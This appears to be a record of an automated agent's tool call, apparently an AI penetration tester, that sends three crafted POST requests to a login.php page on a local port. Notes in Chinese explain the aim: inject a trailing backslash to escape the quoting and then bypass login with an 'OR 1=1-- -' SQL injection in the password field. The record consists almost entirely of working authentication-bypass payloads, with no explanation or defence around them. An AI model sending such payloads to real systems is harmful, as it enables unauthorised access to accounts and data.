# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"login_backslash_error","params":{"max-body-size":1500,"packet":"POST /login.php HTTP/1.1\r\nHost: 127.0.0.1:33085\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 26\r\nConnection: close\r\n\r\nusername=admin\\\u0026password=x","redirect-times":0,"timeout":10},"reason":"用尾部反斜杠破坏引号配对, 观察是否出现 SQL 错误 (验证注入点)","tool_name":"do_http_request"},{"identifier":"login_backslash_bypass1","params":{"max-body-size":1500,"packet":"POST /login.php HTTP/1.1\r\nHost: 127.0.0.1:33085\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 37\r\nConnection: close\r\n\r\nusername=\\\u0026password=%20OR%201=1--%20-","redirect-times":0,"timeout":10},"reason":"反斜杠转义绕过: username 单反斜杠 + password 注入 OR 1=1","tool_name":"do_http_request"},{"identifier":"login_backslash_bypass2","params":{"max-body-size":1500,"packet":"POST /login.php HTTP/1.1\r\nHost: 127.0.0.1:33085\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 42\r\nConnection: close\r\n\r\nusername=admin\\\u0026password=%20OR%201=1--%20-","redirect-times":0,"timeout":10},"reason":"反斜杠转义绕过变体: username=admin\\\\ + password 注入","tool_name":"do_http_request"}],"identifier":"login_backslash_sqli"}
```

